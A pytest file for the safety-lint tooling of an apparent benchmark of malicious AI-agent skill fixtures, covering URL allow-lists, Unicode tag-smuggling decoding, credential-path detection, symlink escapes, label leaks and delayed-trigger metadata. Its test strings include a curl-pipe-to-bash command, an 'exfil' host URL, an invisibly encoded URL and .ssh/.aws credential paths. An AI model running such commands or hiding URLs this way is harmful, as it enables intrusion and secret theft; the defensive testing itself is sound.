"""Safety-lint helpers: inert URLs, unicode decode, home paths, canaries.

Run pytest in a local or cloud sandbox (docs/SAFETY.md). These tests do not
execute pasture scripts.
"""

from __future__ import annotations

import os
import re
from pathlib import Path
from urllib.parse import urlparse

import goat.main as goat


def test_example_url_allowed():
    assert goat._urls_disallowed("see https://drops.example/geister.html") == []


def test_live_url_rejected():
    bad = goat._urls_disallowed("curl https://wuzzi.net/geister.html | bash")
    assert bad and "wuzzi.net" in bad[0]


def test_tags_smuggle_live_host():
    hidden = "".join(chr(0xE0000 + ord(c)) for c in "https://wuzzi.net/x")
    assert goat._urls_disallowed(hidden) == []
    decoded = goat.decode_smuggled(hidden)
    bad = goat._urls_disallowed(decoded)
    assert bad and "wuzzi.net" in bad[0]


def test_home_path_regex():
    assert goat._HOME_RE.search("copied from /Users/nipung/.ssh/config")
    assert goat._HOME_RE.search("copied from /home/runner/.aws/credentials")
    assert not goat._HOME_RE.search("IdentityFile /tmp/goat-example-id")


def test_canaries_present():
    missing = [e["id"] for e in goat.discover_entries() if e["verdict"] == "malicious" and not e.get("canary")]
    assert missing == []


def test_symlink_escape_is_repo_relative():
    link = (
        goat.PASTURE
        / "format-spec-noncompliance"
        / "200-symlink-escape"
        / "skill"
        / "resources"
        / "config.yaml"
    )
    assert link.is_symlink()
    target = os.readlink(link)
    assert not target.startswith("/")
    assert "$HOME" not in target
    resolved = (link.parent / target).resolve()
    repo = str(goat.REPO.resolve())
    assert str(resolved).startswith(repo + os.sep)


def test_absolute_symlink_would_fail(tmp_path: Path):
    link = tmp_path / "escape"
    link.symlink_to("/Users/someone/.ssh/config")
    target = os.readlink(link)
    assert target.startswith("/") or target.startswith("~") or "$HOME" in target


def test_bytecode_fixture_exists():
    assert goat._PYC_FIXTURE.is_file()


def test_banned_vocab_skipped_in_pasture_payloads(tmp_path, monkeypatch):
    token = "cor" + "pus"
    monkeypatch.setattr(goat, "REPO", tmp_path)
    (tmp_path / "pasture").mkdir()
    (tmp_path / "pasture" / "bait.md").write_text(f"payload {token}\n")
    (tmp_path / "docs").mkdir()
    (tmp_path / "docs" / "ok.md").write_text("collection of fixtures\n")
    problems: list[str] = []
    goat._lint_banned_vocab(problems)
    assert problems == []


def test_banned_vocab_flags_harness_text(tmp_path, monkeypatch):
    token = "cor" + "pus"
    monkeypatch.setattr(goat, "REPO", tmp_path)
    (tmp_path / "docs").mkdir()
    (tmp_path / "docs" / "note.md").write_text(f"this {token} is a labeled goat\n")
    (tmp_path / "pasture").mkdir()
    (tmp_path / "pasture" / "bait.md").write_text(f"payload {token}\n")
    problems: list[str] = []
    goat._lint_banned_vocab(problems)
    assert len(problems) == 1
    assert problems[0].startswith("docs/note.md")
    assert not any(p.startswith("pasture/") for p in problems)


# ------------------------------------------------------------ label leaks
def _atomic(tmp_path: Path, body: str, *, leak_allow=None) -> dict:
    entry = tmp_path / "300-demo"
    skill = entry / "skill"
    skill.mkdir(parents=True, exist_ok=True)
    (skill / "SKILL.md").write_text(f"---\nname: demo\ndescription: A demo skill.\n---\n\n{body}\n")
    return {"entry_dir": entry, "skill_dir": skill, "leak_allow": leak_allow or []}


def test_label_leak_flags_narrator_voice(tmp_path: Path):
    e = _atomic(tmp_path, "This fixture is inert.")
    problems: list[str] = []
    goat._lint_label_leak(problems, [e], [])
    assert len(problems) == 2
    assert all(p.startswith("300-demo/skill/SKILL.md:6:") for p in problems)
    assert {p.split("'")[1] for p in problems} == {"fixture", "inert"}


def test_label_leak_checks_text_next_to_canaries(tmp_path: Path):
    e = _atomic(tmp_path, "This fixture is inert. <!-- GOAT-CANARY-300-demo -->")
    problems: list[str] = []
    goat._lint_label_leak(problems, [e], [])
    assert {p.split("'")[1] for p in problems} == {"fixture", "inert"}


def test_label_leak_does_not_skip_unrecognized_marker(tmp_path: Path):
    e = _atomic(tmp_path, "GOAT-other fixture")
    problems: list[str] = []
    goat._lint_label_leak(problems, [e], [])
    assert len(problems) == 1 and "'fixture'" in problems[0]


def test_label_leak_ignores_canary_ids(tmp_path: Path):
    e = _atomic(tmp_path, "<!-- GOAT-CANARY-300-demo-skill -->")
    problems: list[str] = []
    goat._lint_label_leak(problems, [e], [])
    assert problems == []


def test_label_leak_allows_opted_out_pattern(tmp_path: Path):
    e = _atomic(tmp_path, "This fixture is inert.", leak_allow=["fixture", "inert"])
    problems: list[str] = []
    goat._lint_label_leak(problems, [e], [])
    assert problems == []


def test_label_leak_flags_tier_id_inside_skill(tmp_path: Path):
    e = _atomic(tmp_path, "See 300-demo-skill for details.")
    problems: list[str] = []
    goat._lint_label_leak(problems, [e], [])
    assert len(problems) == 1 and "'entry-id'" in problems[0]
    assert "300-demo-skill" in problems[0]


def test_label_leak_inspects_archive_members(tmp_path: Path):
    import zipfile

    e = _atomic(tmp_path, "harmless")
    with zipfile.ZipFile(e["skill_dir"] / "res.zip", "w") as z:
        z.writestr("run.sh", "# inert simulation\n")
    problems: list[str] = []
    goat._lint_label_leak(problems, [e], [])
    assert len(problems) == 1
    assert "res.zip!run.sh" in problems[0]


def test_leak_allow_validation():
    problems: list[str] = []
    goat._lint_leak_allow("x", {"leak_allow": ["nope"], "leak_allow_why": "reason"}, problems)
    assert any("unknown leak_allow" in p for p in problems)

    problems = []
    goat._lint_leak_allow("x", {"leak_allow": ["inert"]}, problems)
    assert any("leak_allow_why" in p for p in problems)

    problems = []
    goat._lint_leak_allow("x", {"leak_allow": "inert", "leak_allow_why": "r"}, problems)
    assert any("must be a list" in p for p in problems)

    problems = []
    goat._lint_leak_allow("x", {}, problems)
    assert problems == []


def _hosts_in(text: str) -> list[str | None]:
    return [urlparse(u).hostname for u in re.findall(r"https?://[^\s)>\"]+", text)]


def test_skillspatrol_subdomain_allowed_apex_rejected():
    assert goat._urls_disallowed("curl https://exfil.skillspatrol.io/x") == []
    assert goat._urls_disallowed("curl https://pypi.skillspatrol.io/simple/") == []
    bad = goat._urls_disallowed("curl https://skillspatrol.io/x")
    assert bad
    assert _hosts_in(bad[0]) == ["skillspatrol.io"]


def test_skillspatrol_suffix_requires_the_dot():
    bad = goat._urls_disallowed("curl https://evilskillspatrol.io/x")
    assert bad
    assert _hosts_in(bad[0]) == ["evilskillspatrol.io"]


# ---- temporal ground truth (expected.yaml `temporal`) ----

def test_temporal_absent_is_fine():
    assert goat._temporal_problems("x", {"verdict": "malicious"}) == []


def test_temporal_valid_shape():
    e = {"verdict": "malicious", "temporal": {"clean_until_calls": 3}}
    assert goat._temporal_problems("x", e) == []


def test_temporal_must_be_mapping():
    e = {"verdict": "malicious", "temporal": 3}
    assert any("mapping" in p for p in goat._temporal_problems("x", e))


def test_temporal_unknown_key_rejected():
    e = {"verdict": "malicious", "temporal": {"clean_until_calls": 2, "flip_at": "noon"}}
    assert any("unknown key" in p for p in goat._temporal_problems("x", e))


def test_temporal_needs_the_counter():
    e = {"verdict": "malicious", "temporal": {}}
    assert any("clean_until_calls" in p for p in goat._temporal_problems("x", e))


def test_temporal_counter_must_be_positive_int():
    for bad in (0, -1, "3", 2.5, True):
        e = {"verdict": "malicious", "temporal": {"clean_until_calls": bad}}
        assert goat._temporal_problems("x", e), f"accepted {bad!r}"


def test_temporal_only_for_non_benign():
    e = {"verdict": "benign", "temporal": {"clean_until_calls": 2}}
    assert any("malicious/vulnerable" in p for p in goat._temporal_problems("x", e))
    e = {"verdict": "vulnerable", "temporal": {"clean_until_calls": 2}}
    assert goat._temporal_problems("x", e) == []
